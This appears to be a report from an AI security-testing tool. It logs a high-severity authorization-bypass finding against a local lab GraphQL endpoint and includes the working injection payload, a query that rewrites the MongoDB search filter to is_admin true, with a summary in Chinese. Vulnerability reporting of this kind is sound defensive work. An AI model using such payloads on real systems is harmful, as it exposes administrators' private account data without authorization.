# Tool Call Report: cybersecurity-risk

## Basic Info

- **Tool**: cybersecurity-risk
- **Task**: 1-4
- **Identifier**: report_idor_graphql_risk
- **Call ID**: 3KvMbSIuVQY9MJkZbP8X4yuuOwN

## Parameters

Parameter generation took **3.32s**

### Raw AI Response

``````````
{"@action":"call-tool","tool":"cybersecurity-risk","identifier":"report_idor_graphql_risk","params":{"target":"http://127.0.0.1:5003/api/users","title":"GraphQL users 接口 search 参数越权获取 admin 数据 / GraphQL Search Parameter Injection Exposes Admin Users","type":"auth-bypass","severity":"high","parameter":"search (GraphQL argument, JSON filter string)","payload":"query { users(search: \"{\\\"is_admin\\\": true}\", options: \"{\\\"skip\\\": 0, \\\"limit\\\": 10}\") { username email } }","summary":"/api/users 为 GraphQL POST 接口，search 参数为服务端直传 MongoDB 的过滤条件 JSON 字符串，前端默认注入 is_admin:false 过滤，服务端未做任何鉴权约束，攻击者可直接改写过滤条件为 {\"is_admin\": true} 绕过用户列表的 admin 屏蔽，越权返回 admin 与 admin2 的完整数据。该漏洞可导致内部管理员账号信息泄露，并为进一步枚举敏感字段提供入口。"},"response-file":"/home/djx/yakit-projects/temp/http-response-3489940475.txt"}
``````````

### Parsed Parameters (YAML)

``````````yaml
parameter: search (GraphQL argument, JSON filter string)
payload: 'query { users(search: "{\"is_admin\": true}", options: "{\"skip\": 0, \"limit\": 10}") { username email } }'
severity: high
summary: '/api/users 为 GraphQL POST 接口，search 参数为服务端直传 MongoDB 的过滤条件 JSON 字符串，前端默认注入 is_admin:false 过滤，服务端未做任何鉴权约束，攻击者可直接改写过滤条件为 {"is_admin": true} 绕过用户列表的 admin 屏蔽，越权返回 admin 与 admin2 的完整数据。该漏洞可导致内部管理员账号信息泄露，并为进一步枚举敏感字段提供入口。'
target: http://127.0.0.1:5003/api/users
title: GraphQL users 接口 search 参数越权获取 admin 数据 / GraphQL Search Parameter Injection Exposes Admin Users
type: auth-bypass
``````````

## Execution Result

(empty)

## STDOUT

``````````
[risk][HIGH] GraphQL Search Parameter Injection Exposes Admin Users | URL: http://127.0.0.1:5003/api/users | Type: auth-bypass
``````````

## STDERR

(empty)
